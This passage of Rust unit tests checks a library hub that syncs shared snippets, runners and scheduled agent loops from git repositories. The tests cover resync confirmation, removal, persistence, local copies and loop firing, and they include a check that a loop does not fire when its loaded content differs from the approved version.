    #[test]
    fn request_resync_ignored_when_unknown_busy_or_held() {
        let (mut hub, id) = loaded_hub();
        assert_eq!(
            hub.request_resync(Uuid::from_u128(0xDEAD)),
            ResyncRequest::Ignored
        );
        hub.begin(id, JobKind::Update, T0 + 1).expect("begin");
        assert_eq!(hub.request_resync(id), ResyncRequest::Ignored);
        assert_eq!(hub.runtime(id).unwrap().busy, Some(JobKind::Update));

        let mut held = LibraryHub::default();
        let a = held.add("file:///A", "", "").expect("add");
        held.hold_startup();
        assert_eq!(held.request_resync(a), ResyncRequest::Ignored);
        assert_eq!(held.runtime(a).and_then(|r| r.busy), None);
    }

    #[test]
    fn check_is_never_started_by_begin() {
        let (mut hub, id) = loaded_hub();
        assert!(hub.begin(id, JobKind::Check, T0 + 1).is_none());
        assert_eq!(hub.actions(id), FREE_ACTIONS);
    }

    #[test]
    fn no_clone_or_no_changes_start_the_resync_at_once() {
        for changes in [
            LocalChanges::NoClone,
            LocalChanges::None,
            LocalChanges::Changes {
                files: 0,
                commits: 0,
            },
        ] {
            let (mut hub, id) = loaded_hub();
            assert_eq!(hub.request_resync(id), ResyncRequest::Check);
            let decision = hub.finish_check(id, changes, T0 + 50);
            let CheckDecision::Start(spec) = decision else {
                panic!("{changes:?} must start without a dialog, got {decision:?}");
            };
            assert_eq!(spec.id, id);
            assert_eq!(spec.kind, JobKind::Resync);
            assert_eq!(spec.url, "file:///R");
            assert_eq!(hub.runtime(id).unwrap().busy, Some(JobKind::Resync));
            assert_eq!(hub.runtime(id).unwrap().last_attempt, Some(T0 + 50));
            assert_eq!(hub.actions(id), BUSY_ACTIONS);
        }
    }

    #[test]
    fn changes_ask_with_the_counts_and_free_the_library() {
        let (mut hub, id) = loaded_hub();
        let before = hub.runtime(id).cloned();
        assert_eq!(hub.request_resync(id), ResyncRequest::Check);
        let decision = hub.finish_check(
            id,
            LocalChanges::Changes {
                files: 2,
                commits: 1,
            },
            T0 + 50,
        );
        assert_eq!(
            decision,
            CheckDecision::Confirm(ResyncConfirm::Counted {
                files: 2,
                commits: 1
            })
        );
        // No re-sync until confirmed; nothing else changed.
        assert_eq!(hub.runtime(id).cloned(), before);
        assert_eq!(hub.actions(id), FREE_ACTIONS);
    }

    #[test]
    fn unknown_asks_generic_and_keeps_the_error_state() {
        let (mut hub, id) = loaded_hub();
        hub.begin(id, JobKind::Update, T0 + 1).expect("begin");
        hub.finish(
            outcome(id, JobKind::Update, Err(failed()), Ok(parsed(LIB_FILE))),
            T0 + 1,
        );
        let before = hub.runtime(id).cloned();
        assert_eq!(before.as_ref().unwrap().git_error, Some(failed()));
        let last_pull_ok = hub.config(id).unwrap().last_pull_ok;

        assert_eq!(hub.request_resync(id), ResyncRequest::Check);
        assert_eq!(
            hub.finish_check(id, LocalChanges::Unknown, T0 + 50),
            CheckDecision::Confirm(ResyncConfirm::Generic)
        );
        assert_eq!(hub.runtime(id).cloned(), before);
        assert_eq!(hub.config(id).unwrap().last_pull_ok, last_pull_ok);
        assert_eq!(hub.actions(id), FREE_ACTIONS);
    }

    #[test]
    fn finish_check_without_a_running_check_is_ignored() {
        let (mut hub, id) = loaded_hub();
        assert_eq!(
            hub.finish_check(id, LocalChanges::None, T0 + 5),
            CheckDecision::Ignored
        );
        assert_eq!(hub.actions(id), FREE_ACTIONS);
        hub.begin(id, JobKind::Update, T0 + 6).expect("begin");
        assert_eq!(
            hub.finish_check(id, LocalChanges::None, T0 + 7),
            CheckDecision::Ignored
        );
        assert_eq!(hub.runtime(id).unwrap().busy, Some(JobKind::Update));
        assert_eq!(
            hub.finish_check(Uuid::from_u128(0xBEEF), LocalChanges::None, T0),
            CheckDecision::Ignored
        );
    }

    #[test]
    fn actions_busy_during_startup_hold() {
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///A", "", "").expect("add");
        hub.hold_startup();
        let held = hub.actions(a);
        assert!(held.busy);
        assert!(!held.pull_now && !held.resync && !held.remove);
        assert_eq!(hub.request_resync(a), ResyncRequest::Ignored);
        assert_eq!(hub.remove(a), Err(RemoveError::Busy));
        hub.release_startup();
        let free = hub.actions(a);
        assert!(!free.busy);
        assert!(free.pull_now && free.resync && free.remove);
    }

    #[test]
    fn actions_of_unknown_library_are_all_false() {
        let hub = LibraryHub::default();
        assert_eq!(hub.actions(Uuid::from_u128(7)), LibActions::default());
        assert_eq!(
            LibActions::default(),
            LibActions {
                busy: false,
                pull_now: false,
                resync: false,
                remove: false
            }
        );
    }

    // --- Remove ---

    #[test]
    fn remove_drops_config_runtime_loops_and_confirmations_of_that_library_only() {
        let (mut hub, id, _) = hub_with_loop_on();
        let other = hub.add("file:///O", "", "").expect("add");
        let confirmed = RunnerContent {
            prompt: "review".to_string(),
            preset: Some("Claude".to_string()),
            auto_mode_presses: 2,
            placement: crate::RunnerPlacement::default(),
            require_input: false,
        };
        for lib in [id, other] {
            hub.runner_confirmations.push(SharedRunnerConfirmation {
                library: lib,
                name: "R".to_string(),
                confirmed: confirmed.clone(),
            });
        }
        hub.shared_loops.push(SharedLoopState {
            library: other,
            ..hub.shared_loops[0].clone()
        });

        let removed = hub.remove(id).expect("free library is removed");
        assert_eq!(removed.id, id);
        assert_eq!(removed.url, "file:///R");
        assert!(hub.config(id).is_none());
        assert!(hub.runtime(id).is_none());
        assert!(hub.items(id).is_none());
        assert_eq!(hub.shared_loops.len(), 1);
        assert_eq!(hub.shared_loops[0].library, other);
        assert_eq!(hub.runner_confirmations.len(), 1);
        assert_eq!(hub.runner_confirmations[0].library, other);
        assert_eq!(hub.configs.len(), 1);
        assert_eq!(hub.remove(id), Err(RemoveError::NotFound));
    }

    // --- Rename ---

    #[test]
    fn rename_trims_and_keeps_last_attempt() {
        let (mut hub, id) = loaded_hub();
        assert!(hub.rename(id, "  Team  "));
        let cfg = hub.config(id).expect("configured");
        assert_eq!(cfg.name, "Team");
        assert_eq!(cfg.url, "file:///R");
        assert_eq!(cfg.branch, "");
        assert_eq!(hub.runtime(id).and_then(|r| r.last_attempt), Some(T0));
        assert!(hub.runtime(id).is_some_and(|r| r.busy.is_none()));
        assert!(hub.rename(id, "   "));
        assert_eq!(hub.config(id).expect("configured").name, "");
        assert!(!hub.rename(Uuid::from_u128(5), "x"));
    }

    // --- finish ---

    #[test]
    fn finish_ok_loads_items_sets_last_pull_ok_and_reconciles() {
        let (mut hub, id, _) = hub_with_loop_on();
        hub.begin(id, JobKind::Update, T0 + 300).expect("begin");
        // `L` changed upstream → switched off.
        let changed = LIB_FILE.replace("prompt = \"go\"", "prompt = \"gone\"");
        let fx = hub.finish(
            outcome(id, JobKind::Update, Ok(()), Ok(parsed(&changed))),
            T0 + 310,
        );
        assert_eq!(fx.switched_off, vec!["L".to_string()]);
        assert!(hub.shared_loops.is_empty());
        let rt = hub.runtime(id).expect("runtime");
        assert_eq!(rt.busy, None);
        assert_eq!(rt.git_error, None);
        assert_eq!(rt.file_error, None);
        assert_eq!(
            rt.items
                .as_ref()
                .map(|p| p.loops[0].content.prompt.as_str()),
            Some("gone")
        );
        assert_eq!(hub.config(id).and_then(|c| c.last_pull_ok), Some(T0 + 310));
    }

    #[test]
    fn finish_with_file_error_empties_items_and_does_not_reconcile() {
        let (mut hub, id, _) = hub_with_loop_on();
        hub.begin(id, JobKind::Update, T0 + 300).expect("begin");
        let fx = hub.finish(
            outcome(id, JobKind::Update, Ok(()), Err(FileError::NotUtf8)),
            T0 + 310,
        );
        assert!(fx.switched_off.is_empty());
        assert_eq!(hub.shared_loops.len(), 1, "no reconciliation");
        let rt = hub.runtime(id).expect("runtime");
        assert_eq!(rt.items, Some(ParsedLibrary::default()));
        assert_eq!(rt.file_error, Some(FileError::NotUtf8));
        assert_eq!(hub.config(id).and_then(|c| c.last_pull_ok), Some(T0 + 310));
    }

    #[test]
    fn finish_update_git_error_keeps_last_pull_ok_and_records_git_error() {
        let (mut hub, id) = loaded_hub();
        hub.begin(id, JobKind::Update, T0 + 300).expect("begin");
        hub.finish(
            outcome(id, JobKind::Update, Err(failed()), Ok(parsed(LIB_FILE))),
            T0 + 310,
        );
        assert_eq!(hub.config(id).and_then(|c| c.last_pull_ok), Some(T0));
        assert_eq!(
            hub.runtime(id).and_then(|r| r.git_error.clone()),
            Some(failed())
        );
        // The (old) clone is still read and loaded.
        assert_eq!(hub.items(id).map(|p| p.snippets.len()), Some(1));
    }

    #[test]
    fn double_failure_resync_keeps_items_and_loops() {
        let (mut hub, id, _) = hub_with_loop_on();
        let items_before = hub.items(id).cloned();
        let loops_before = hub.shared_loops.clone();
        assert_eq!(hub.request_resync(id), ResyncRequest::Check);
        assert_eq!(
            hub.finish_check(id, LocalChanges::Unknown, T0 + 50),
            CheckDecision::Confirm(ResyncConfirm::Generic)
        );
        hub.begin(id, JobKind::Resync, T0 + 50)
            .expect("begin resync");
        let err = GitFailure::ResyncRestoreFailed {
            replace: "denied".to_string(),
            restore: "denied".to_string(),
            leftover: "x.o-1".to_string(),
        };
        let fx = hub.finish(
            outcome(
                id,
                JobKind::Resync,
                Err(err.clone()),
                Err(FileError::Missing),
            ),
            T0 + 60,
        );
        assert!(fx.switched_off.is_empty());
        let rt = hub.runtime(id).expect("runtime");
        assert_eq!(rt.items, items_before);
        assert_eq!(
            rt.items.as_ref().map(|p| p.snippets[0].name.as_str()),
            Some("A")
        );
        assert_eq!(rt.file_error, None);
        assert_eq!(rt.git_error, Some(err));
        assert_eq!(rt.busy, None);
        assert_eq!(hub.shared_loops, loops_before);
        assert_eq!(hub.config(id).and_then(|c| c.last_pull_ok), Some(T0));
    }

    #[test]
    fn contrast_failed_update_with_missing_file_empties_items() {
        let (mut hub, id, _) = hub_with_loop_on();
        let loops_before = hub.shared_loops.clone();
        hub.begin(id, JobKind::Update, T0 + 50).expect("begin");
        let fx = hub.finish(
            outcome(id, JobKind::Update, Err(failed()), Err(FileError::Missing)),
            T0 + 60,
        );
        assert!(fx.switched_off.is_empty());
        let rt = hub.runtime(id).expect("runtime");
        assert_eq!(rt.items, Some(ParsedLibrary::default()));
        assert_eq!(rt.file_error, Some(FileError::Missing));
        assert_eq!(hub.shared_loops, loops_before, "not reconciled");
    }

    #[test]
    fn finish_resync_ok_applies_like_update() {
        let (mut hub, id, _) = hub_with_loop_on();
        hub.begin(id, JobKind::Resync, T0 + 50).expect("begin");
        let fx = hub.finish(
            outcome(id, JobKind::Resync, Ok(()), Ok(parsed(""))),
            T0 + 60,
        );
        assert!(fx.switched_off.is_empty());
        assert!(hub.shared_loops.is_empty());
        assert_eq!(hub.items(id), Some(&ParsedLibrary::default()));
        assert_eq!(hub.config(id).and_then(|c| c.last_pull_ok), Some(T0 + 60));
    }

    #[test]
    fn finish_of_removed_library_is_ignored() {
        let (mut hub, id) = loaded_hub();
        assert!(hub.remove(id).is_ok());
        let fx = hub.finish(
            outcome(id, JobKind::Update, Ok(()), Ok(parsed(LIB_FILE))),
            T0,
        );
        assert!(fx.switched_off.is_empty());
        assert!(hub.runtime(id).is_none());
        assert!(hub.configs.is_empty());
    }

    // --- Persistence ---

    fn settings_with_libraries() -> Settings {
        let mut s = Settings::default();
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///A", "", "Alpha").expect("add");
        let b = hub.add("file:///B", "dev", "").expect("add");
        hub.configs[0].last_pull_ok = Some(T0);
        hub.shared_loops.push(SharedLoopState {
            library: a,
            name: "L".to_string(),
            run_id: Uuid::from_u128(0xF00),
            project_id: PROJECT,
            last_run: Some(T0),
            approved: approved_l(),
            pinned_preset_id: Some(CLAUDE_ID),
        });
        hub.runner_confirmations.push(SharedRunnerConfirmation {
            library: b,
            name: "R".to_string(),
            confirmed: RunnerContent {
                prompt: "review".to_string(),
                preset: None,
                auto_mode_presses: 0,
                placement: crate::RunnerPlacement::default(),
                require_input: false,
            },
        });
        hub.write_into(&mut s);
        s
    }

    #[test]
    fn take_from_then_write_into_roundtrips_in_memory() {
        let mut s = settings_with_libraries();
        let libraries = s.libraries.clone();
        let loops = s.shared_loops.clone();
        let confirmations = s.shared_runner_confirmations.clone();
        assert_eq!(libraries.len(), 2);
        assert_eq!(loops.len(), 1);
        assert_eq!(confirmations.len(), 1);

        let hub = LibraryHub::take_from(&mut s);
        assert!(s.libraries.is_empty());
        assert!(s.shared_loops.is_empty());
        assert!(s.shared_runner_confirmations.is_empty());
        assert_eq!(hub.configs, libraries);
        assert!(hub.runtime(libraries[0].id).is_none());

        hub.write_into(&mut s);
        assert_eq!(s.libraries, libraries);
        assert_eq!(s.shared_loops, loops);
        assert_eq!(s.shared_runner_confirmations, confirmations);
    }

    #[test]
    fn take_from_default_settings_is_an_empty_hub() {
        let mut s = Settings::default();
        let hub = LibraryHub::take_from(&mut s);
        assert!(hub.configs.is_empty());
        assert!(hub.shared_loops.is_empty());
        assert!(hub.runner_confirmations.is_empty());
        assert!(!hub.actions(Uuid::from_u128(1)).busy);
    }

    #[test]
    fn write_into_from_empty_hub_clears_settings() {
        let mut s = settings_with_libraries();
        LibraryHub::default().write_into(&mut s);
        assert!(s.libraries.is_empty());
        assert!(s.shared_loops.is_empty());
        assert!(s.shared_runner_confirmations.is_empty());
    }

    // --- Local copies ---

    struct Lists {
        snippets: Vec<Snippet>,
        runners: Vec<Runner>,
        loops: Vec<Loop>,
    }

    impl Lists {
        fn new() -> Self {
            let lp = |n: u128| Loop {
                id: Uuid::from_u128(n),
                name: format!("loop{n}"),
                preset_id: None,
                project_id: PROJECT,
                auto_mode_presses: 0,
                prompt: "p".to_string(),
                schedule: LoopSchedule::EveryHours { hours: 1 },
                post_run: PostRunAction::Leave,
                enabled: true,
                last_run: None,
            };
            Self {
                snippets: vec![Snippet {
                    id: Uuid::from_u128(1),
                    name: "mine".to_string(),
                    text: "t".to_string(),
                    submit: false,
                }],
                runners: Vec::new(),
                loops: vec![lp(10), lp(11)],
            }
        }

        fn lists(&mut self) -> LocalLists<'_> {
            LocalLists {
                snippets: &mut self.snippets,
                runners: &mut self.runners,
                loops: &mut self.loops,
            }
        }

        fn lens(&self) -> (usize, usize, usize) {
            (self.snippets.len(), self.runners.len(), self.loops.len())
        }
    }

    #[test]
    fn copy_snippet_appends_and_returns_index() {
        let (hub, id) = loaded_hub();
        let mut l = Lists::new();
        let k = key(id, LibKind::Snippet, "A");
        assert_eq!(
            hub.make_local_copy(&k, &claude(), None, None, T0, l.lists()),
            Ok(1)
        );
        assert_eq!(l.snippets[1].name, "A");
        assert_eq!(l.snippets[1].text, "alpha");
        assert!(l.snippets[1].submit);
        assert_eq!(l.lens(), (2, 0, 2));
    }

    #[test]
    fn copy_runner_resolves_preset() {
        let (hub, id) = loaded_hub();
        let mut l = Lists::new();
        let k = key(id, LibKind::Runner, "R");
        assert_eq!(
            hub.make_local_copy(&k, &claude(), None, None, T0, l.lists()),
            Ok(0)
        );
        assert_eq!(l.runners[0].preset_id, Some(CLAUDE_ID));
        assert_eq!(l.runners[0].prompt, "review");
        assert_eq!(l.runners[0].auto_mode_presses, 2);
    }

    #[test]
    fn copy_loop_is_off_in_active_project_armed_at_now() {
        let (hub, id) = loaded_hub();
        let mut l = Lists::new();
        let p = Uuid::from_u128(0x77);
        let k = key(id, LibKind::Loop, "L");
        assert_eq!(
            hub.make_local_copy(&k, &claude(), None, Some(p), 4242, l.lists()),
            Ok(2)
        );
        let copy = &l.loops[2];
        assert!(!copy.enabled);
        assert_eq!(copy.project_id, p);
        assert_eq!(copy.last_run, Some(4242));
        assert_eq!(copy.name, "L");
        assert_eq!(copy.preset_id, Some(CLAUDE_ID));
    }

    #[test]
    fn copy_errors_leave_every_list_untouched() {
        let (hub, id) = loaded_hub();
        let mut l = Lists::new();
        let lp = key(id, LibKind::Loop, "L");
        assert_eq!(
            hub.make_local_copy(&lp, &claude(), None, None, T0, l.lists()),
            Err(CopyError::NoProject)
        );
        assert_eq!(l.lens(), (1, 0, 2));
        let lost = key(id, LibKind::Runner, "Lost");
        assert_eq!(
            hub.make_local_copy(&lost, &claude(), None, Some(PROJECT), T0, l.lists()),
            Err(CopyError::PresetNotFound("Nope".to_string()))
        );
        assert_eq!(l.lens(), (1, 0, 2));
        let gone = key(id, LibKind::Snippet, "Nope");
        assert_eq!(
            hub.make_local_copy(&gone, &claude(), None, Some(PROJECT), T0, l.lists()),
            Err(CopyError::Gone)
        );
        let other_lib = key(Uuid::from_u128(3), LibKind::Snippet, "A");
        assert_eq!(
            hub.make_local_copy(&other_lib, &claude(), None, Some(PROJECT), T0, l.lists()),
            Err(CopyError::Gone)
        );
        assert_eq!(l.lens(), (1, 0, 2));
    }

    // --- Shared loop fire ---

    fn scheduled(now: u64) -> FireMode {
        FireMode::Scheduled { now, now_tod: 0 }
    }

    #[test]
    fn scheduled_fire_when_due_and_records_last_run() {
        let (mut hub, id, run_id) = hub_with_loop_on();
        let k = key(id, LibKind::Loop, "L");
        let none = HashSet::new();
        let exists = |p: Uuid| p == PROJECT;
        assert!(
            hub.prepare_shared_fire(
                &k,
                &claude(),
                scheduled(T0 + 3599),
                T0 + 3599,
                &none,
                &exists
            )
            .fire()
            .is_none()
        );
        assert_eq!(hub.shared_loops[0].last_run, Some(T0));
        let fire = hub
            .prepare_shared_fire(
                &k,
                &claude(),
                scheduled(T0 + 3600),
                T0 + 3600,
                &none,
                &exists,
            )
            .fire()
            .expect("due");
        assert_eq!(
            fire,
            SharedFire {
                run_id,
                project_id: PROJECT,
                name: "L".to_string(),
                content: approved_l(),
                preset_id: CLAUDE_ID,
            }
        );
        assert_eq!(hub.shared_loops[0].last_run, Some(T0 + 3600));
    }

    #[test]
    fn fire_skipped_while_already_running() {
        let (mut hub, id, run_id) = hub_with_loop_on();
        let k = key(id, LibKind::Loop, "L");
        let running: HashSet<Uuid> = [run_id].into_iter().collect();
        let exists = |_: Uuid| true;
        assert!(
            hub.prepare_shared_fire(
                &k,
                &claude(),
                scheduled(T0 + 3601),
                T0 + 3601,
                &running,
                &exists
            )
            .fire()
            .is_none()
        );
        assert!(
            hub.prepare_shared_fire(&k, &claude(), FireMode::Manual, T0 + 1, &running, &exists)
                .fire()
                .is_none()
        );
        assert_eq!(hub.shared_loops[0].last_run, Some(T0));
    }

    #[test]
    fn manual_fire_ignores_schedule() {
        let (mut hub, id, _) = hub_with_loop_on();
        let k = key(id, LibKind::Loop, "L");
        let fire = hub
            .prepare_shared_fire(
                &k,
                &claude(),
                FireMode::Manual,
                T0 + 1,
                &HashSet::new(),
                &|_| true,
            )
            .fire();
        assert!(fire.is_some());
        assert_eq!(hub.shared_loops[0].last_run, Some(T0 + 1));
    }

    #[test]
    fn fire_skipped_when_project_is_missing() {
        let (mut hub, id, _) = hub_with_loop_on();
        let k = key(id, LibKind::Loop, "L");
        assert!(
            hub.prepare_shared_fire(
                &k,
                &claude(),
                FireMode::Manual,
                T0 + 1,
                &HashSet::new(),
                &|_| false
            )
            .fire()
            .is_none()
        );
        assert_eq!(hub.shared_loops[0].last_run, Some(T0));
    }

    #[test]
    fn fire_skipped_when_loaded_content_differs_from_approved() {
        let (mut hub, id, _) = hub_with_loop_on();
        hub.shared_loops[0].approved.prompt = "old".to_string();
        let k = key(id, LibKind::Loop, "L");
        for mode in [FireMode::Manual, scheduled(T0 + 99_999)] {
            assert!(
                hub.prepare_shared_fire(&k, &claude(), mode, T0 + 99_999, &HashSet::new(), &|_| {
                    true
                })
                .fire()
                .is_none()
            );
        }
        assert_eq!(hub.shared_loops[0].last_run, Some(T0));
    }

    #[test]
    fn fire_skipped_when_off() {
        let (mut hub, id) = loaded_hub();
        let k = key(id, LibKind::Loop, "L");
        assert_eq!(
            hub.prepare_shared_fire(
                &k,
                &claude(),
                FireMode::Manual,
                T0,
                &HashSet::new(),
                &|_| true
            ),
            SharedFireOutcome::Skip
        );
    }

    #[test]
    fn unresolved_preset_switches_off_when_due_or_clicked() {
        let renamed = {
            let mut p = claude();
            p[0].name = "Claude2".to_string();
            p
        };
        let off =
            SharedFireOutcome::SwitchedOff(LoopOffReason::PresetNotFound("Claude".to_string()));
        for (mode, now) in [
            (scheduled(T0 + 3600), T0 + 3600),
            (FireMode::Manual, T0 + 30),
        ] {
            let (mut hub, id, _) = hub_with_loop_on();
            let k = key(id, LibKind::Loop, "L");
            assert_eq!(
                hub.prepare_shared_fire(&k, &renamed, mode, now, &HashSet::new(), &|_| true),
                off
            );
            assert!(hub.shared_loops.is_empty());
            assert_eq!(
                hub.prepare_shared_fire(
                    &k,
                    &renamed,
                    scheduled(T0 + 7200),
                    T0 + 7200,
                    &HashSet::new(),
                    &|_| true
                ),
                SharedFireOutcome::Skip
            );
        }
    }

    #[test]
    fn unresolved_agent_kept_on_while_it_would_not_run_anyway() {
        let (mut hub, id, run_id) = hub_with_loop_on();
        let k = key(id, LibKind::Loop, "L");
        let running: HashSet<Uuid> = [run_id].into_iter().collect();
        let none = HashSet::new();
        let cases: [(FireMode, &HashSet<Uuid>, bool); 3] = [
            (scheduled(T0 + 30), &none, true),
            (FireMode::Manual, &running, true),
            (FireMode::Manual, &none, false),
        ];
        for (mode, active, project) in cases {
            assert_eq!(
                hub.prepare_shared_fire(&k, &[], mode, T0 + 30, active, &|_| project),
                SharedFireOutcome::Skip
            );
            assert_eq!(hub.shared_loops.len(), 1);
            assert_eq!(hub.shared_loops[0].last_run, Some(T0));
        }
    }

    #[test]
    fn preset_less_loop_uses_its_pin_or_is_switched_off() {
        let file = LIB_FILE.replace(
            "preset = \"Claude\"\nauto_mode_presses = 1",
            "auto_mode_presses = 1",
        );
        let without_preset = LoopContent {
            preset: None,
            ..approved_l()
        };
        let hub_with_pin = |pin: Option<Uuid>| {
            let (mut hub, id) = loaded_hub();
            hub.begin(id, JobKind::Update, T0).expect("begin");
            hub.finish(outcome(id, JobKind::Update, Ok(()), Ok(parsed(&file))), T0);
            hub.shared_loops.push(SharedLoopState {
                library: id,
                name: "L".to_string(),
                run_id: Uuid::from_u128(0xF00),
                project_id: PROJECT,
                last_run: Some(T0),
                approved: without_preset.clone(),
                pinned_preset_id: pin,
            });
            (hub, id)
        };
        let fire = |hub: &mut LibraryHub, id: Uuid| {
            hub.prepare_shared_fire(
                &key(id, LibKind::Loop, "L"),
                &claude(),
                scheduled(T0 + 3600),
                T0 + 3600,
                &HashSet::new(),
                &|_| true,
            )
        };
        let (mut hub, id) = hub_with_pin(Some(CLAUDE_ID));
        match fire(&mut hub, id) {
            SharedFireOutcome::Fire(f) => {
                assert_eq!(f.preset_id, CLAUDE_ID);
                assert_eq!(f.to_runtime_loop().preset_id, Some(CLAUDE_ID));
            }
            other => panic!("expected a fire, got {other:?}"),
        }
        let (mut hub, id) = hub_with_pin(Some(Uuid::from_u128(0xDEAD)));
        assert_eq!(
            fire(&mut hub, id),
            SharedFireOutcome::SwitchedOff(LoopOffReason::PinnedPresetDeleted)
        );
        assert!(hub.shared_loops.is_empty());
        let (mut hub, id) = hub_with_pin(None);
        assert_eq!(
            fire(&mut hub, id),
            SharedFireOutcome::SwitchedOff(LoopOffReason::NoAgentPinned)
        );
        assert!(hub.shared_loops.is_empty());
    }

    #[test]
    fn copy_of_a_preset_less_loop_takes_the_toolbar_preset() {
        let file = LIB_FILE
            .replace(
                "preset = \"Claude\"\nauto_mode_presses = 1",
                "auto_mode_presses = 1",
            )
            .replace(
                "preset = \"Claude\"\nauto_mode_presses = 2",
                "auto_mode_presses = 2",
            );
        let (mut hub, id) = loaded_hub();
        hub.begin(id, JobKind::Update, T0).expect("begin");
        hub.finish(outcome(id, JobKind::Update, Ok(()), Ok(parsed(&file))), T0);
        let codex = Uuid::from_u128(0xC2);
        hub.shared_loops.push(SharedLoopState {
            library: id,
            name: "L".to_string(),
            run_id: Uuid::from_u128(0xF00),
            project_id: PROJECT,
            last_run: Some(T0),
            approved: LoopContent {
                preset: None,
                ..approved_l()
            },
            pinned_preset_id: Some(CLAUDE_ID),
        });
        let mut l = Lists::new();
        let lp = key(id, LibKind::Loop, "L");
        assert_eq!(
            hub.make_local_copy(&lp, &claude(), Some(codex), Some(PROJECT), T0, l.lists()),
            Ok(2)
        );
        assert_eq!(l.loops[2].preset_id, Some(codex));
        assert_eq!(
            hub.make_local_copy(&lp, &claude(), None, Some(PROJECT), T0, l.lists()),
            Ok(3)
        );
        assert_eq!(l.loops[3].preset_id, None);
        let r = key(id, LibKind::Runner, "R");
        assert_eq!(
            hub.make_local_copy(&r, &claude(), Some(codex), Some(PROJECT), T0, l.lists()),
            Ok(0)
        );
        assert_eq!(l.runners[0].preset_id, None);
    }

    #[test]
    fn to_runtime_loop_uses_fire_content_and_run_id() {
        let fire = SharedFire {
            run_id: Uuid::from_u128(0xF00),
            project_id: PROJECT,
            name: "L".to_string(),
            content: LoopContent {
                prompt: "go {{input}}".to_string(),
                preset: Some("Claude".to_string()),
                auto_mode_presses: 4,
                schedule: LoopSchedule::EveryMinutes { minutes: 5 },
                post_run: PostRunAction::Exit,
            },
            preset_id: CLAUDE_ID,
        };
        let l = fire.to_runtime_loop();
        assert_eq!(l.id, Uuid::from_u128(0xF00));
        assert_eq!(l.name, "L");
        assert_eq!(l.project_id, PROJECT);
        assert_eq!(l.preset_id, Some(CLAUDE_ID));
        assert_eq!(l.prompt, "go {{input}}");
        assert_eq!(l.auto_mode_presses, 4);
        assert_eq!(l.schedule, LoopSchedule::EveryMinutes { minutes: 5 });
        assert_eq!(l.post_run, PostRunAction::Exit);
        let instance = l.build_instance(&claude()[0]);
        assert_eq!(instance.system_prompt.as_deref(), Some("go"));
        assert_eq!(instance.custom_name.as_deref(), Some("L"));
        assert_eq!(instance.auto_mode_presses, 4);
    }

    // --- Menu sections ---

    #[test]
    fn library_menu_sections_omit_libraries_without_items_of_that_kind() {
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///team-a", "", "").expect("add");
        let b = hub.add("file:///team-b", "", "").expect("add");
        let _unread = hub.add("file:///team-c", "", "").expect("add");
        hub.begin(a, JobKind::Update, T0).expect("begin");
        hub.finish(
            outcome(
                a,
                JobKind::Update,
                Ok(()),
                Ok(parsed(
                    "[[snippets]]\nname=\"s1\"\n[[snippets]]\nname=\"s2\"\n",
                )),
            ),
            T0,
        );
        hub.begin(b, JobKind::Update, T0).expect("begin");
        hub.finish(
            outcome(b, JobKind::Update, Ok(()), Err(FileError::Missing)),
            T0,
        );
        let snippets = hub.library_menu_sections(LibKind::Snippet);
        assert_eq!(snippets.len(), 1);
        assert_eq!(snippets[0].config.id, a);
        assert_eq!(snippets[0].items.snippets.len(), 2);
        assert!(hub.library_menu_sections(LibKind::Runner).is_empty());
        assert!(hub.library_menu_sections(LibKind::Loop).is_empty());
    }

    #[test]
    fn library_menu_sections_follow_add_order() {
        let mut hub = LibraryHub::default();
        let a = hub.add("file:///a", "", "").expect("add");
        let b = hub.add("file:///b", "", "").expect("add");
        for id in [b, a] {
            hub.begin(id, JobKind::Update, T0).expect("begin");
            hub.finish(
                outcome(id, JobKind::Update, Ok(()), Ok(parsed(LIB_FILE))),
                T0,
            );
        }
        let ids: Vec<Uuid> = hub
            .library_menu_sections(LibKind::Loop)
            .iter()
            .map(|s| s.config.id)
            .collect();
        assert_eq!(ids, vec![a, b]);
    }

    // --- Lookups by identity ---

    #[test]
    fn loaded_lookups_by_identity() {
        let (hub, id) = loaded_hub();
        assert_eq!(
            hub.loaded_runner(&key(id, LibKind::Runner, "R"))
                .map(|r| r.content.prompt.as_str()),
            Some("review")
        );
        assert!(hub.loaded_runner(&key(id, LibKind::Loop, "R")).is_none());
        assert!(hub.loaded_loop(&key(id, LibKind::Loop, "L")).is_some());
        assert!(
            hub.loaded_snippet(&key(id, LibKind::Snippet, "A"))
                .is_some()
        );
        assert!(
            hub.loaded_snippet(&key(id, LibKind::Snippet, "B"))
                .is_none()
        );
        assert!(hub.file_ok(id));
    }

    // --- Startup cleanup ---

    #[test]
    fn stale_lib_dir_entries_are_everything_but_configured_ids() {
        let a = Uuid::from_u128(0xA);
        let b = Uuid::from_u128(0xB);
        let names = vec![
            a.to_string(),
            b.to_string(),
            format!("{a}.tmp"),
            "stray.txt".to_string(),
        ];
        assert_eq!(
            stale_lib_dir_entries(&names, &[a]),
            vec![b.to_string(), format!("{a}.tmp"), "stray.txt".to_string()]
        );
        assert_eq!(stale_lib_dir_entries(&names, &[]), names);
        assert!(stale_lib_dir_entries(&[], &[a]).is_empty());
    }

    // --- muxel Cloud libraries ---

    #[test]
    fn a_cloud_library_shows_like_a_library_but_is_never_saved() {
        let mut hub = LibraryHub::default();
        let team = Uuid::from_u128(0x7EA);
        assert!(
            hub.set_cloud_library(team, "Acme", Some(parsed(LIB_FILE)))
                .switched_off
                .is_empty()
        );
        assert!(hub.is_cloud(team));
        let sections = hub.library_menu_sections(LibKind::Loop);
        assert_eq!(sections.len(), 1);
        assert_eq!(sections[0].config.name, "Acme");
        assert!(
            hub.loaded_runner(&key(team, LibKind::Runner, "R"))
                .is_some()
        );
        // Not a git library: no jobs, no Settings → Libraries row, not saved.
        assert!(hub.due_updates(T0).is_empty());
        assert!(hub.begin(team, JobKind::Update, T0).is_none());
        assert_eq!(hub.actions(team), LibActions::default());
        let mut settings = Settings::default();
        hub.write_into(&mut settings);
        assert!(settings.libraries.is_empty());
        // Nor do its items reach the lists personal sync uploads.
        let defaults = Settings::default();
        let names = |s: &Settings| {
            (
                s.runners.iter().map(|r| r.name.clone()).collect::<Vec<_>>(),
                s.snippets
                    .iter()
                    .map(|r| r.name.clone())
                    .collect::<Vec<_>>(),
                s.loops.iter().map(|r| r.name.clone()).collect::<Vec<_>>(),
            )
        };
        assert_eq!(names(&settings), names(&defaults));

        // A turned-on loop switches off when the team changes it…
        hub.shared_loops.push(SharedLoopState {
            library: team,
            name: "L".to_string(),
            run_id: Uuid::from_u128(0xF00),
            project_id: PROJECT,
